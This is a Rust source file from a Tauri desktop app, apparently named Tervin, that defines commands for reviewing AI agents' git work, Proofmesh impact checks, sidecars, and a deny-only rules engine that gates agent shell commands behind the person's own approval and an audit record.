/// no path: the host's project and the worktrees it holds are all it reads.
#[tauri::command]
pub async fn overlap_report(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::review_git::OverlapReport> {
    let seen = crate::review_git::Seen::of(&state);
    let (git, board, project) = (state.git.clone(), state.work.clone(), state.project_root());
    blocking(move || crate::review_git::overlap(&git, &board, &project, &seen)).await
}

/// What is unmerged in every checkout of this project, and every merge or rebase left
/// partway in one (spec 013 US1).
#[tauri::command]
pub async fn git_conflicts(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::review_git::ConflictReport> {
    let seen = crate::review_git::Seen::of(&state);
    let (git, board, project) = (state.git.clone(), state.work.clone(), state.project_root());
    blocking(move || crate::review_git::conflicts(&git, &board, &project, &seen)).await
}

/// What one checkout's committed change reaches and which tests reach it, per Proofmesh
/// (#340). A press, never on opening Review: Proofmesh may index the head commit first, and
/// runs git over the repository to do it, under the trust the person gave Proofmesh.
#[tauri::command]
pub async fn proofmesh_reach(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
) -> Result<crate::proofmesh::Reach> {
    let seen = crate::review_git::Seen::of(&state);
    let app = Arc::clone(&state);
    blocking(move || {
        let (git, board, project) = (app.git.clone(), app.work.clone(), app.project_root());
        let checkout = crate::review_git::checkout(&git, &board, &project, &seen, root.as_deref())?;
        crate::review_git::reach(&git, &app.proofmesh, &project, &checkout)
    })
    .await
}

/// How stale Proofmesh's snapshot of the open project is, and its watch's row (#343). Starts
/// nothing: `proofmesh status` reads the snapshot and the working tree.
#[tauri::command]
pub async fn proofmesh_freshness(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::proofmesh_watch::Freshness> {
    let app = Arc::clone(&state);
    blocking(move || {
        Ok(crate::proofmesh_watch::freshness(
            &app.proofmesh,
            &app.proofmesh_watch,
            &app.git,
            &app.project_root(),
        ))
    })
    .await
}

/// The open project's sidecars, each with where it stands and what it waits on (spec 041).
#[tauri::command]
pub async fn sidecar_list(state: State<'_, Arc<AppState>>) -> Result<crate::sidecar::SidecarList> {
    let app = Arc::clone(&state);
    // A `.tervin/` walk, a hash of each file a command line names and a database read.
    blocking(move || Ok(crate::sidecar::list(&app))).await
}

/// Start a sidecar on the person's press, for exactly what `shown` says the row showed: the
/// project, the `.tervin/` digest and the repository files. Returns at once; a hold waits on the
/// approval sheet.
#[tauri::command]
pub async fn sidecar_start(
    state: State<'_, Arc<AppState>>,
    name: String,
    shown: crate::sidecar::Shown,
) -> Result<crate::sidecar::Started> {
    let app = Arc::clone(&state);
    blocking(move || {
        crate::sidecar::start(&app, &name, &shown).map_err(|e| CommandError::new("sidecar", e))
    })
    .await
}

/// Stop a sidecar of the open project.
#[tauri::command]
pub async fn sidecar_stop(state: State<'_, Arc<AppState>>, name: String) -> Result<()> {
    let app = Arc::clone(&state);
    blocking(move || {
        crate::sidecar::stop(&app, &name);
        Ok(())
    })
    .await
}

/// What a sidecar of the open project printed, kept in its 64 KiB ring, as its own words.
#[tauri::command]
pub async fn sidecar_log(state: State<'_, Arc<AppState>>, name: String) -> Result<Option<String>> {
    let app = Arc::clone(&state);
    blocking(move || Ok(crate::sidecar::log(&app, &name))).await
}

/// What the window should draw before the next contribution event arrives.
#[tauri::command]
pub async fn sidecar_contributions(
    state: State<'_, Arc<AppState>>,
) -> Result<Vec<crate::sidecar::Group>> {
    let app = Arc::clone(&state);
    blocking(move || Ok(crate::sidecar::contributions(&app))).await
}

/// A press answers only the form that was on the sheet, even if its sidecar restarted.
#[tauri::command]
pub async fn form_answer(
    state: State<'_, Arc<AppState>>,
    sidecar: String,
    form_id: String,
    answer: crate::sidecar::FormAnswer,
) -> Result<()> {
    let app = Arc::clone(&state);
    blocking(move || {
        crate::sidecar::answer_form(&app, &sidecar, &form_id, answer)
            .map_err(|e| CommandError::new("sidecar", e))
    })
    .await
}

/// The host is waiting on this id alone. The window never supplies a destination.
#[tauri::command]
pub fn thread_form_answer(
    state: State<'_, Arc<AppState>>,
    form_id: String,
    answer: agent_runtime::runtime::FormReply,
) -> Result<()> {
    state
        .thread_forms
        .answer(&form_id, answer)
        .map_err(|e| CommandError::new("thread_form", e))
}

/// Start `proofmesh watch` for the open project, on the person's press (#343). The project is
/// the one open in Tervin, never a path the window names: `expected` is the project the window
/// showed the row for, compared and never used, so a press is refused once the project moved.
#[tauri::command]
pub async fn proofmesh_watch_start(
    state: State<'_, Arc<AppState>>,
    expected: String,
) -> Result<crate::proofmesh_watch::Freshness> {
    let app = Arc::clone(&state);
    blocking(move || {
        let project = app.project_root();
        let shown = std::fs::canonicalize(&project).unwrap_or_else(|_| project.clone());
        if shown.display().to_string() != expected {
            return Err(CommandError::new(
                "project_changed",
                "The project changed since this row was drawn, so nothing was started.",
            ));
        }
        app.proofmesh_watch
            .start(&app.proofmesh, &app.git, &project, || app.project_root())
            .map_err(|e| CommandError::new("proofmesh", e))?;
        Ok(crate::proofmesh_watch::freshness(
            &app.proofmesh,
            &app.proofmesh_watch,
            &app.git,
            &project,
        ))
    })
    .await
}

/// A verification recipe an agent prepared, as the person's Proofmesh holds it for the open
/// project (#344). Runs nothing: `get_verification` reads it, and its binding is drawn for the
/// person to read before the press that approves it.
#[tauri::command]
pub async fn proofmesh_recipe(
    state: State<'_, Arc<AppState>>,
    id: String,
) -> Result<crate::verification::Recipe> {
    crate::verification::read(&state.proofmesh, &state.project_root(), &id)
        .await
        .map_err(|e| CommandError::new("proofmesh", e))
}

/// Approve and run the recipe `id`, on the person's press, where it is still the one drawn:
/// `binding_hash` is the hash of the binding the window showed, compared and never used (#344).
/// Each of the two commands is put to Rules as the person's own and is a Ledger row of theirs.
#[tauri::command]
pub async fn proofmesh_recipe_run(
    state: State<'_, Arc<AppState>>,
    id: String,
    binding_hash: String,
) -> Result<crate::verification::Ran> {
    let project = state.project_root();
    // Read again at the press: the window's copy is only what it was shown.
    let current = crate::verification::read(&state.proofmesh, &project, &id)
        .await
        .map_err(|e| CommandError::new("proofmesh", e))?;
    let app = Arc::clone(&state);
    blocking(move || {
        crate::verification::approve_and_run(
            &app.proofmesh,
            &project,
            &current,
            &binding_hash,
            // Rules is asked about the project the press was made in, or not at all.
            |command| {
                if app.project_root() != project {
                    return Err(CommandError::new(
                        "project_changed",
                        "Another project is open now, so it was not approved or run.",
                    ));
                }
                crate::work::permit(&app, command)
            },
            |run| {
                app.store
                    .append_run(run)
                    .map(|_| ())
                    .map_err(|e| e.to_string())
            },
        )
        .map_err(|e| CommandError::new("proofmesh", e))
    })
    .await
}

/// Stop the watch, on the person's press (#343).
#[tauri::command]
pub async fn proofmesh_watch_stop(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::proofmesh_watch::Freshness> {
    state.proofmesh_watch.stop("Stopped by you.");
    proofmesh_freshness(state).await
}

/// Run `work` in the one checkout `root` names exactly ([`crate::review_git::checkout`]).
///
/// The verdict lock is held throughout, so no squash, launch or worktree removal of
/// Tervin's own runs in the middle of it. These are Tauri commands and nothing else: the
/// control socket and the agents' tools have no way to them, so only a press in the window
/// settles a conflict.
async fn in_checkout<T: Send + 'static>(
    state: &AppState,
    root: Option<String>,
    work: impl FnOnce(&git_service::GitService, &crate::review_git::Checkout) -> Result<T>
        + Send
        + 'static,
) -> Result<T> {
    let _held = state.verdicts.lock().await;
    let seen = crate::review_git::Seen::of(state);
    let (git, board, project) = (state.git.clone(), state.work.clone(), state.project_root());
    blocking(move || {
        let checkout = crate::review_git::checkout(&git, &board, &project, &seen, root.as_deref())?;
        work(&git, &checkout)
    })
    .await
}

/// Settle one block of a conflicted file, or the whole file. True once git has the file
/// marked resolved.
#[tauri::command]
pub async fn git_resolve_conflict(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
    path: String,
    snapshot: String,
    resolution: git_service::Resolution,
) -> Result<bool> {
    in_checkout(&state, root, move |git, checkout| {
        Ok(git.resolve(&checkout.path, &path, &snapshot, &resolution)?)
    })
    .await
}

#[tauri::command]
pub async fn git_operation_continue(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
    token: String,
) -> Result<()> {
    in_checkout(&state, root, move |git, checkout| {
        Ok(git.operation_continue(&checkout.path, &token)?)
    })
    .await
}

#[tauri::command]
pub async fn git_operation_abort(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
    token: String,
) -> Result<()> {
    in_checkout(&state, root, move |git, checkout| {
        Ok(git.operation_abort(&checkout.path, &token)?)
    })
    .await
}

/// Every checkout of this project Review's git views may name, the project's own first.
#[tauri::command]
pub async fn git_checkouts(
    state: State<'_, Arc<AppState>>,
) -> Result<Vec<crate::review_git::Checkout>> {
    let seen = crate::review_git::Seen::of(&state);
    let (git, board, project) = (state.git.clone(), state.work.clone(), state.project_root());
    blocking(move || crate::review_git::checkouts(&git, &board, &project, &seen)).await
}

/// The commits behind the project and every live Task (spec 013 US3).
#[tauri::command]
pub async fn git_graph(state: State<'_, Arc<AppState>>) -> Result<crate::review_git::GraphReport> {
    let seen = crate::review_git::Seen::of(&state);
    let (git, board, project) = (state.git.clone(), state.work.clone(), state.project_root());
    let runs = state.store.clone();
    blocking(move || crate::review_git::graph(&git, &board, &runs, &project, &seen)).await
}

/// Who last changed each line of `path` in one checkout, as last committed there.
#[tauri::command]
pub async fn git_blame_with_agent(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
    path: String,
) -> Result<crate::review_git::BlameReport> {
    let (board, project) = (state.work.clone(), state.project_root());
    let runs = state.store.clone();
    in_checkout(&state, root, move |git, checkout| {
        crate::review_git::blame(git, &board, &runs, &project, checkout, &path)
    })
    .await
}

/// Every stash in this repository, newest first: they belong to it and not to a checkout.
#[tauri::command]
pub async fn git_stash_list(state: State<'_, Arc<AppState>>) -> Result<Vec<git_service::Stash>> {
    in_checkout(&state, None, |git, checkout| {
        Ok(git.stash_list(&checkout.path)?)
    })
    .await
}

#[tauri::command]
pub async fn git_stash_show(state: State<'_, Arc<AppState>>, sha: String) -> Result<Vec<FileDiff>> {
    in_checkout(&state, None, move |git, checkout| {
        Ok(git.stash_show(&checkout.path, &sha)?)
    })
    .await
}

/// Put a stash's changes into one checkout, and keep it.
#[tauri::command]
pub async fn git_stash_apply(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
    sha: String,
) -> Result<()> {
    in_checkout(&state, root, move |git, checkout| {
        crate::review_git::stash_apply(git, checkout, &sha, false)
    })
    .await
}

/// [`git_stash_apply`], and drop it once all of it has applied.
#[tauri::command]
pub async fn git_stash_pop(
    state: State<'_, Arc<AppState>>,
    root: Option<String>,
    sha: String,
) -> Result<()> {
    in_checkout(&state, root, move |git, checkout| {
        crate::review_git::stash_apply(git, checkout, &sha, true)
    })
    .await
}

#[tauri::command]
pub async fn git_stash_drop(
    state: State<'_, Arc<AppState>>,
    sha: String,
    confirm: bool,
) -> Result<()> {
    in_checkout(&state, None, move |git, checkout| {
        crate::review_git::stash_drop(git, checkout, &sha, confirm)
    })
    .await
}

/// The checkpoints of one agent's copy of the repo, newest first (spec 017).
#[tauri::command]
pub async fn checkpoint_list(
    state: State<'_, Arc<AppState>>,
    root: String,
) -> Result<Vec<git_service::Checkpoint>> {
    in_checkout(&state, Some(root), |git, checkout| {
        crate::review_git::checkpoints(git, checkout)
    })
    .await
}

/// Put one agent's copy of the repo back as a checkpoint holds it. The answer is the
/// checkpoint of what was there before, which restoring puts back (spec 017).
#[tauri::command]
pub async fn checkpoint_restore(
    state: State<'_, Arc<AppState>>,
    root: String,
    sha: String,
) -> Result<String> {
    let host = state.inner().clone();
    let project = state.project_root();
    in_checkout(&state, Some(root), move |git, checkout| {
        let running = |thread: &ThreadId| {
            host.threads
                .read()
                .get(thread)
                .is_some_and(|t| t.session.is_running() || t.session.turn_active())
        };
        crate::review_git::checkpoint_restore(git, checkout, &project, &sha, running)
    })
    .await
}

/// What rebasing one agent's branch onto the project would replay, and the command that
/// would do it (spec 013 US4).
#[tauri::command]
pub async fn git_rebase_plan(
    state: State<'_, Arc<AppState>>,
    root: String,
    steps: Option<Vec<git_service::RebaseStep>>,
) -> Result<git_service::RebasePlan> {
    let project = state.project_root();
    in_checkout(&state, Some(root), move |git, checkout| {
        crate::review_git::rebase_plan(git, &project, checkout, steps.as_deref())
    })
    .await
}

/// Run the rebase that was shown, and no other.
#[tauri::command]
pub async fn git_rebase_run(
    state: State<'_, Arc<AppState>>,
    root: String,
    steps: Vec<git_service::RebaseStep>,
    shown: String,
) -> Result<git_service::Rebased> {
    let project = state.project_root();
    in_checkout(&state, Some(root), move |git, checkout| {
        crate::review_git::rebase_run(git, &project, checkout, &steps, &shown)
    })
    .await
}

/// Each claim's Task key and that Task's current Role, through the Task whose Thread made
/// the claim (spec 013 FR-003). A Thread no Task launched keeps all three absent.
pub fn name_claims_by_task(
    claims: &mut [PathAttribution],
    tasks: &[tervin_work::Task],
    roles: &[tervin_work::Role],
) {
    for claim in claims
        .iter_mut()
        .flat_map(|c| std::iter::once(&mut c.author).chain(c.also.iter_mut()))
    {
        let Some(task) = tasks
            .iter()
            .find(|t| t.thread_id.as_ref().map(|id| id.as_str()) == Some(claim.thread_id.as_str()))
        else {
            continue;
        };
        claim.task_key = Some(task.key.clone());
        if let Some(role) = task
            .role_id
            .as_ref()
            .and_then(|id| roles.iter().find(|r| &r.id == id))
        {
            claim.role_name = Some(role.name.clone());
            claim.role_colour = Some(role.colour.clone());
        }
    }
}

/// The code map, one source on a press (spec 053; `crate::code_map` says what each arm
/// reads and runs). It takes no path: the project is the host's, as [`crate::work`]'s
/// `role_list` takes it, so the webview cannot point it at another tree, and the answer
/// names the root it read so the window can drop one for a project it has since left.
/// Defined here rather than in `code_map.rs` because `generate_handler!` registers this
/// module's and `work.rs`'s commands, and a third module of commands is a decision
/// `ipc.registered.test.ts` asks to be made out loud; this one needed none.
#[tauri::command]
pub async fn code_map_read(
    state: State<'_, Arc<AppState>>,
    source: crate::code_map::CodeMapSource,
) -> Result<crate::code_map::CodeMap> {
    let root = state.project_root();
    blocking(move || {
        crate::code_map::read(source, &root).map_err(|e| CommandError::new("code_map", e))
    })
    .await
}

/// Runtime id → the name that runtime calls itself.
pub fn runtime_display_names(
    registry: &agent_runtime::RuntimeRegistry,
) -> std::collections::HashMap<String, String> {
    let mut names: std::collections::HashMap<String, String> = agent_runtime::GENERIC_AGENTS
        .iter()
        .map(|a| (a.runtime_id.to_string(), a.display_name.to_string()))
        .collect();
    // Adapters last, so an adapter's own name wins over a generic entry for the same
    // id: the adapter is the thing that produced the event, and the generic entry only
    // ever knew a binary's name. No shipped pair collides any more — Codex was the one,
    // and `a_generic_entry_never_names_an_agent_that_has_an_adapter` now fails the build
    // rather than letting this line quietly absorb the next one.
    for adapter in registry.snapshot() {
        names.insert(
            adapter.runtime_id().to_string(),
            adapter.identity().display_name,
        );
    }
    names
}

/// Group recorded claims by the file they name, newest first.
///
/// Separate from the command so it can be driven against a real store and a real
/// repository without a Tauri handle.
///
/// `running` names each Thread this window holds as it was started, which the registry's entry
/// for its runtime id may no longer be (#133); `names` names the rest.
pub fn attribute_paths(
    repo: &Path,
    rows: Vec<block_engine::FileAttribution>,
    names: &std::collections::HashMap<String, String>,
    running: &std::collections::HashMap<ThreadId, String>,
) -> Vec<PathAttribution> {
    // Insertion order is the answer's order — the store hands these over newest first,
    // and a map that sorted by path would lose that.
    let mut order: Vec<String> = Vec::new();
    let mut claims: std::collections::HashMap<String, Vec<ThreadClaim>> =
        std::collections::HashMap::new();

    for row in rows {
        let Some(path) = repo_relative(repo, &row.path, row.cwd.as_deref()) else {
            continue;
        };
        let entry = claims.entry(path.clone()).or_insert_with(|| {
            order.push(path);
            Vec::new()
        });
        // A Thread that edited one file forty times is one claim on it. The count is
        // not the point; who touched it is.
        if entry.iter().any(|c| c.thread_id == row.thread_id) {
            continue;
        }
        entry.push(ThreadClaim {
            runtime_name: running
                .get(&ThreadId::from_external(row.thread_id.clone()))
                .or_else(|| names.get(&row.runtime_id))
                .cloned()
                .unwrap_or_else(|| row.runtime_id.clone()),
            thread_id: row.thread_id,
            runtime_id: row.runtime_id,
            ts: row.ts,
            task_key: None,
            role_name: None,
            role_colour: None,
        });
    }

    order
        .into_iter()
        .filter_map(|path| {
            let mut threads = claims.remove(&path)?.into_iter();
            let author = threads.next()?;
            Some(PathAttribution {
                path,
                author,
                also: threads.collect(),
            })
        })
        .collect()
}

/// A recorded path as `git diff` would name it, or nothing.
///
/// Nothing in three cases, and each is a claim Tervin declines to make rather than a
/// failure: a relative path with no directory to resolve it against; a path that is
/// not valid UTF-8, which would have to be mangled to be reported at all; and a path
/// outside this repository. The last one is the common one and the important one — a
/// Thread working in its own worktree changed `src/lib.rs` *there*, and the project
/// tree's `src/lib.rs` is a different file that Thread never touched.
fn repo_relative(repo: &Path, path: &str, cwd: Option<&str>) -> Option<String> {
    let raw = Path::new(path);
    let absolute = if raw.is_absolute() {
        raw.to_path_buf()
    } else {
        Path::new(cwd?).join(raw)
    };
    // `strip_prefix` rather than a string comparison, because it matches whole
    // components: a repository at `/src/tervin` must not swallow `/src/tervin-app`.
    absolute
        .strip_prefix(repo)
        .ok()?
        .to_str()
        .map(str::to_string)
}

// ============================================================ rules

#[tauri::command]
pub fn rules_list(state: State<'_, Arc<AppState>>) -> Vec<rules_engine::PolicyRule> {
    state.rules.rules()
}

/// What the window sends to add a rule (spec 006).
///
/// Never an id or a source: the host assigns both, and `deny_unknown_fields` refuses a
/// draft that carries either rather than ignoring it, so a window cannot mark its own
/// rule built in or reuse another rule's id.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RuleDraft {
    pub name: String,
    pub pattern: rules_engine::Pattern,
    pub effect: rules_engine::Effect,
    /// Shown when the rule decides; the engine's "Matched rule “name”." when absent.
    #[serde(default)]
    pub reason: Option<String>,
}

/// Why `rule` is not one the window may put in force, or `None`.
///
/// **Deny only.** A deny rule decides before grants and holds nothing, so it can neither
/// answer for a person nor seed a standing grant. An ask rule can do the second (spec 006,
/// review round 1: a Workspace approval of a line only the rule held outlives the rule as
/// a grant), and an allow rule answers before the classifier; neither is added here.
pub fn rule_refusal(rule: &rules_engine::PolicyRule) -> Option<CommandError> {
    if rule.name.trim().is_empty() {
        return Some(CommandError::new("rule_name", "A rule needs a name."));
    }
    if rule.pattern.text().trim().is_empty() {
        return Some(CommandError::new("rule_pattern", "A rule needs a pattern."));
    }
    if let rules_engine::Pattern::Program { program } = &rule.pattern {
        if program.contains(char::is_whitespace) {
            return Some(CommandError::new(
                "rule_pattern",
                "A program is one word, such as rm. To deny a command with its options, choose \
                 Starts with.",
            ));
        }
    }
    if let Some(error) = rule.pattern.regex_error() {
        return Some(CommandError::new(
            "rule_regex",
            format!("The pattern is not a regular expression this engine can read: {error}"),
        ));
    }
    if rule.effect != rules_engine::Effect::Deny {
        return Some(CommandError::new(
            "deny_only",
            "Rules added here deny. A rule that asks or allows can change what is let \
             through without asking, so this build does not add one from the window.",
        ));
    }
    None
}

/// The rule a draft becomes, or why it does not.
pub fn rule_from_draft(
    draft: RuleDraft,
) -> std::result::Result<rules_engine::PolicyRule, CommandError> {
    let mut pattern = draft.pattern;
    if let rules_engine::Pattern::Program { program } = &mut pattern {
        // What a rule is matched against is the program's name, so `/bin/rm` denies `rm`.
        *program = program
            .trim()
            .rsplit('/')
            .next()
            .unwrap_or_default()
            .to_string();
    }
    let mut rule = rules_engine::PolicyRule::new(draft.name.trim(), pattern, draft.effect);
    if let Some(reason) = draft.reason.filter(|r| !r.trim().is_empty()) {
        rule.reason = reason.trim().to_string();
    }
    match rule_refusal(&rule) {
        Some(refusal) => Err(refusal),
        None => Ok(rule),
    }
}

/// One change to a rule as the store takes it: the row it is kept in, and the audit row saying
/// what the rule matches and does, with the rule itself as JSON.
fn rule_change(
    rule: &rules_engine::PolicyRule,
    key: String,
    value: Option<String>,
    phase: &'static str,
) -> std::result::Result<block_engine::RecordedSetting, CommandError> {
    Ok(block_engine::RecordedSetting {
        key,
        value,
        action: match rule.pattern.text() {
            "" => rule.name.clone(),
            text => text.to_string(),
        },
        phase,
        decision: match rule.effect {
            rules_engine::Effect::Deny => "deny",
            _ => "ask",
        },
        detail: serde_json::to_string(rule)?,
    })
}

/// The body of [`rules_add`]: validated, saved with its audit row, and only then in force
/// (`RulesEngine::edit_rules`). A failed write refuses the change with the store's error, and
/// nothing is saved, recorded or in force.
pub fn add_user_rule(
    state: &AppState,
    draft: RuleDraft,
) -> std::result::Result<rules_engine::PolicyRule, CommandError> {
    let rule = rule_from_draft(draft)?;
    state.rules.edit_rules(|set| {
        state.store.record_settings(&[rule_change(
            &rule,
            format!("{}{}", crate::state::USER_RULE_PREFIX, rule.id),
            Some(serde_json::to_string(&rule)?),
            "rule_added",
        )?])?;
        set.push(rule.clone());
        Ok::<_, CommandError>(())
    })?;
    Ok(rule)
}

/// The body of [`rules_remove`]: `false` for an id this Tervin does not hold, with nothing
/// written; refused for a built-in rule; otherwise recorded, and only then out of force.
pub fn remove_user_rule(state: &AppState, id: &str) -> std::result::Result<bool, CommandError> {
    let Some(rule) = state.rules.rules().into_iter().find(|r| r.id == id) else {
        return Ok(false);
    };
    if rule.source == rules_engine::RuleSource::Project {
        return Err(CommandError::new(
            "project_rule",
            "This rule is read from the project's .tervin/policy.yaml; change the file to change it.",
        ));
    }
    if rule.source != rules_engine::RuleSource::User {
        return Err(CommandError::new(
            "built_in_rule",
            "This rule ships with Tervin and cannot be removed.",
        ));
    }
    confirm_loosening(
        state,
        &format!("remove the rule “{}”", first_line(&rule.name)),
    )?;
    state.rules.edit_rules(|set| {
        let Some(i) = set
            .iter()
            .position(|r| r.id == id && r.source == rules_engine::RuleSource::User)
        else {
            return Ok(false);
        };
        state.store.record_settings(&[rule_change(
            &set[i],
            format!("{}{id}", crate::state::USER_RULE_PREFIX),
            None,
            "rule_removed",
        )?])?;
        set.remove(i);
        Ok(true)
    })
}

/// The body of [`rules_switch`]: every one of `ids` switched, or none. Refused for a rule that
/// is not a built-in one that asks: what always blocks stays on (spec 006 T028).
pub fn switch_built_in_rules(
    state: &AppState,
    ids: &[String],
    on: bool,
) -> std::result::Result<(), CommandError> {
    let switch = |set: &mut Vec<rules_engine::PolicyRule>| {
        let mut changes = Vec::new();
        for id in ids {
            let Some(rule) = set.iter_mut().find(|r| r.id == *id && r.can_be_switched()) else {
                return Err(CommandError::new(
                    "not_switchable",
                    "Only a built-in rule that asks can be switched off or on. Nothing was changed.",
                ));
            };
            // Written even where it is already so here: another Tervin may have stored otherwise.
            rule.enabled = on;
            changes.push(rule_change(
                rule,
                format!("{}{id}", crate::state::RULE_SWITCH_PREFIX),
                Some(if on { "on" } else { "off" }.to_string()),
                if on {
                    "rule_switched_on"
                } else {
                    "rule_switched_off"
                },
            )?);
        }
        Ok(changes)
    };
    // Put to a copy first, so nobody is asked for a fingerprint over a refusal.
    switch(&mut state.rules.rules())?;
    if !on {
        confirm_loosening(state, "switch off a built-in rule")?;
    }
    state.rules.edit_rules(|set| {
        let changes = switch(set)?;
        state.store.record_settings(&changes)?;
        Ok(())
    })
}

/// Where a person asked for a fingerprint before a risky approval, ask for one before Tervin's
/// rules hold less back: switching off the rule would otherwise be the way round the approval.
pub(crate) fn confirm_loosening(
    state: &AppState,
    what: &str,
) -> std::result::Result<(), CommandError> {
    use crate::macos::touch_id::{self, Requirement, Verdict};

    let why = match touch_id_requirement(state) {
        Requirement::Off => return Ok(()),
        Requirement::Unreadable(why) => why,
        Requirement::On => match touch_id::sensor().confirm(what) {
            Verdict::Confirmed => return Ok(()),
            Verdict::Refused(why) | Verdict::Unavailable(why) => why,
        },
    };
    Err(CommandError::new(
        "unconfirmed",
        format!("This was not confirmed, so nothing was changed. {why}"),
    ))
}

/// Refuses a change that loosens the rules from anywhere but a workspace window. What calls
/// a command is a page Tervin ships, and the quick terminal's has no rules on it. Every
/// workspace window is the same page with the same Settings (#330).
fn from_the_main_window(window: &tauri::Window) -> Result<()> {
    if crate::window::is_workspace(window.label()) {
        return Ok(());
    }
    Err(CommandError::new(
        "not_the_main_window",
        "Rules are changed in Settings, in Tervin's main window.",
    ))
}

#[tauri::command]
pub fn rules_pending(state: State<'_, Arc<AppState>>) -> Vec<ApprovalRequest> {
    state.rules.pending_requests()
}

/// What Proofmesh says the edit behind a waiting request reaches (#342).
///
/// Takes the request's id and no path: the file is the one the arbiter kept when it raised the
/// request, and the project is where Tervin put its Thread. Nothing that decides the request
/// reads the answer.
#[tauri::command]
pub async fn approval_impact(
    state: State<'_, Arc<AppState>>,
    request_id: tervin_core::RequestId,
) -> Result<crate::impact::Impact> {
    use crate::impact::{Impact, Where, WITHIN};
    // Kept only while the request is held, with the Thread that asked: no pending list is read.
    let Some((edit, thread)) = state.holds.edit(&request_id) else {
        return Ok(Impact::Nothing);
    };
    // Where Tervin put the Thread, and never the project open now: a Thread outlives a switch.
    let Some(thread) = thread else {
        return Ok(Impact::Nothing);
    };
    let place = match state.thread_worktree(&thread) {
        Some(ThreadWorktree {
            path: root, repo, ..
        }) => Some(Where { root, repo }),
        None => {
            let threads = state.threads.read();
            let started = threads
                .get(&thread)
                .map(|t| t.placement.cwd().to_path_buf());
            drop(threads);
            started.and_then(|dir| Where::shared(&dir))
        }
    };
    let Some(place) = place else {
        return Ok(Impact::Nothing);
    };
    Ok(crate::impact::of(&state.proofmesh, edit, place, WITHIN).await)
}

/// What Proofmesh says of each declaration one file's uncommitted change deletes (#344).
///
/// The tree is confined the way [`git_diff`]'s is, and the diff is read here, in the mode Review
/// draws it in, rather than taken from the window. A Thread's worktree is asked about as the
/// repository Tervin cut it from. Nothing that accepts or rejects a hunk reads the answer.
#[tauri::command]
pub async fn review_deletions(
    state: State<'_, Arc<AppState>>,
    path: String,
    root: Option<String>,
    mode: DiffMode,
) -> Result<crate::deletions::Checked> {
    use crate::deletions::{Change, Checked, MOST_REMOVED, WITHIN};
    let git = state.git.clone();
    let project = state.project_root();
    let threads = state.thread_worktrees();
    // A turn for the git work, so reads for the window never take every blocking thread.
    let Ok(turn) = crate::impact::advisory_turn().await else {
        return Ok(Checked::Nothing);
    };
    let read = blocking(move || {
        let _turn = turn;
        let dir = review_root(root, &project, &threads)?;
        let Some((repo, within)) = review_scope(&git, &dir)? else {
            return Ok(None);
        };
        within_scope(&within, &path)?;
        // The diff Review draws, in the same mode, so a line here is a line there.
        let Some(diff) = git
            .diff_file(&repo, mode, &path)
            .map_err(CommandError::from)?
        else {
            return Ok(None);
        };
        let lines = || diff.hunks.iter().flat_map(|hunk| &hunk.lines);
        let removed: std::collections::BTreeMap<u32, String> = lines()
            .filter(|line| line.kind == git_service::DiffLineKind::Removed)
            .take(MOST_REMOVED + 1)
            .filter_map(|line| Some((line.old_lineno?, line.content.clone())))
            .collect();
        if removed.is_empty() || removed.len() > MOST_REMOVED {
            return Ok(None);
        }
        let added = lines()
            .filter(|line| line.kind == git_service::DiffLineKind::Added)
            .take(MOST_REMOVED)
            .map(|line| line.content.clone())
            .collect();
        let Ok(old) = git.old_side(&repo, mode, &path) else {
            return Ok(None);
        };
        let change = Change {
            old,
            removed,
            added,
        };
        Ok(Some((repo, path, change)))
    })
    .await?;
    let Some((repo, path, change)) = read else {
        return Ok(Checked::Nothing);
    };
    let cut_from = state
        .worktrees
        .read()
        .values()
        .find(|worktree| worktree.path == repo)
        .map(|worktree| worktree.repo.clone());
    let project = cut_from.unwrap_or(repo);
    Ok(crate::deletions::of(&state.proofmesh, &project, &path, change, WITHIN).await)
}

/// What Tervin would do with a command, without running it.
///
/// Aliases are expanded first: the risk of `deploy` depends entirely on what
/// `deploy` is aliased to.
#[derive(Debug, Serialize)]
pub struct EvaluationResult {
    pub decision: Decision,
    /// Set when an alias changed what will actually run.
    pub expansion: Option<shell_integration::Expansion>,
    /// The dispatch this allowed, for the write that carries it out to name. See
    /// [`crate::origin`].
    pub origin: Option<u64>,
}

/// Who is putting a command to Tervin Rules, and whether Tervin will submit it.
///
/// **Not a fifth actor, and not a rewording of one.** `ActionContext` answers *who is
/// asking* and there are four answers to that; two of the three arms here ask as the same
/// one of them, `user`. What this answers is the different question [`evaluate_action`]
/// needs and cannot see for itself: **if the answer is yes, does Tervin write these bytes
/// into a pane?** That is what decides whether there will be a ledger Run for this
/// command at all, and therefore whether the decision has to be written down somewhere the
/// Run can reach.
///
/// A new caller of [`rules_evaluate`] chooses by answering exactly that question. Getting
/// it wrong in the [`Asker::Person`] direction costs a `Gate::Ungated` on a row Tervin did
/// gate, which is the under-claim this area is documented to fail in; getting it wrong in
/// the other direction leaves an origin that nothing can ever claim, because no write of
/// that line is coming — see [`crate::origin`], where an unclaimed gated origin costs a
/// queue slot and attributes nothing.
#[derive(Debug, Clone, Copy)]
pub enum Asker<'a> {
    /// A person pressed a control, and nothing Tervin writes to a pane follows from the
    /// answer.
    ///
    /// The seam a direct-actuator surface reuses: an allow there ends in an argv the host
    /// sends somewhere that forms no Block, and so writes no ledger row for a decision to
    /// be attached to. Nothing in the shipped product takes this arm today, and a surface
    /// that starts to owes the reader that cost where it is paid. What *is* recorded is a
    /// decision somebody took: [`resolve_request`] writes that row when a held request is
    /// answered.
    Person,
    /// A `.tervin/` workflow or notebook step, which `lib/steprunner.ts` submits itself.
    ///
    /// Asks as the user and its Run says `human`, which is settled — docs/ARCHITECTURE.md
    /// carries the argument, and the actor is not what this arm changes. What it changes
    /// is that the decision is now written down, so the Run at the end of the command can
    /// say which gate let it through instead of *no rule asked about this*, which was
    /// false about a command Tervin held and enforceably allowed.
    Step,
    /// A trigger, firing from a line of output with nobody at the keyboard.
    ///
    /// The name, rather than an actor string: [`ActionContext::trigger`] composes the
    /// actor from it, so this boundary cannot be used to attribute a command to
    /// `claude-code` or to the user.
